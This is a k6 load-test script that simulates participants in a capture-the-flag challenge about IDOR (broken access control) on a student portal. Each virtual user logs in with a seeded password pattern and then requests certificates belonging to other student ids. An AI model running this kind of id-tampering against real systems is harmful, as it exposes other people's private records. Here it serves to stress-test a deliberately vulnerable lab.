// Challenge 2: Wrong Student (IDOR / Broken Access Control)
//
// Real solve path: log in as yourself -> browse your own dashboard,
// marks, applications, certificate -> notice the ?id= parameter on
// /certificate -> start trying other student IDs.
//
// Seeded student IDs are 1038-1051 (12 students), password pattern is
// student{id} (see Wrong Student/app.py init_db()). We log each virtual
// participant in as a random valid student, browse normally, then probe
// a handful of OTHER ids on /certificate — this is exactly the IDOR
// exploration pattern a real participant does, not a blind brute force.
//
// Run standalone:  k6 run scripts/02-wrong-student.js

import http from 'k6/http';
import { check, sleep } from 'k6';
import { Counter } from 'k6/metrics';
import { URLS, thinkTime, randInt, COMMON_HEADERS } from './lib/config.js';

export const studentLoginCount = new Counter('student_login_count');
export const studentIdorSuccessCount = new Counter('student_idor_success_count');

const BASE = URLS.student;
const VALID_IDS = [1038, 1039, 1040, 1041, 1042, 1043, 1044, 1045, 1046, 1047, 1048, 1049, 1050, 1051];

const VUS = Number(__ENV.VUS) || 30;
const DURATION = __ENV.DURATION || '3m';

export const options = {
  scenarios: {
    wrong_student: {
      executor: 'ramping-vus',
      startVUs: 0,
      stages: [
        { duration: '30s', target: VUS },
        { duration: DURATION, target: VUS },
        { duration: '30s', target: 0 },
      ],
    },
  },
  thresholds: {
    http_req_failed: ['rate<0.02'],
    http_req_duration: ['p(95)<2000'],
  },
};

export function studentFlow() {
  const headers = COMMON_HEADERS;
  const myId = VALID_IDS[randInt(0, VALID_IDS.length - 1)];

  const loginPage = http.get(`${BASE}/login`, { headers });
  check(loginPage, { 'login page loads': (r) => r.status === 200 });
  sleep(thinkTime(1, 2));

  const loginRes = http.post(
    `${BASE}/login`,
    { student_id: String(myId), password: `student${myId}` },
    { headers, redirects: 3 }
  );
  const okLogin = check(loginRes, { 'login succeeds (dashboard reached)': (r) => r.status === 200 });
  if (okLogin) studentLoginCount.add(1);
  sleep(thinkTime(1, 3));

  // Normal browsing — every participant does this regardless of IDOR.
  http.get(`${BASE}/profile`, { headers });
  sleep(thinkTime(1, 2));
  http.get(`${BASE}/marks`, { headers });
  sleep(thinkTime(1, 2));
  http.get(`${BASE}/applications`, { headers });
  sleep(thinkTime(1, 2));

  // Own certificate first — normal behavior before anyone gets curious.
  http.get(`${BASE}/certificate?id=${myId}`, { headers });
  sleep(thinkTime(2, 4));

  // IDOR exploration: try a handful of OTHER ids, like a real participant
  // manually editing the URL — not a rapid brute force of all 12.
  const attempts = randInt(2, 5);
  const tried = new Set([myId]);
  for (let i = 0; i < attempts; i++) {
    let otherId = VALID_IDS[randInt(0, VALID_IDS.length - 1)];
    while (tried.has(otherId)) {
      otherId = VALID_IDS[randInt(0, VALID_IDS.length - 1)];
    }
    tried.add(otherId);
    const res = http.get(`${BASE}/certificate?id=${otherId}`, { headers });
    check(res, { 'certificate request handled': (r) => r.status === 200 || r.status === 403 || r.status === 404 });
    if (res.status === 200) {
      studentIdorSuccessCount.add(1);
    }
    sleep(thinkTime(1, 3)); // "reading someone else's certificate" pause
  }

  sleep(thinkTime(1, 2));
}

export default function () {
  studentFlow();
}
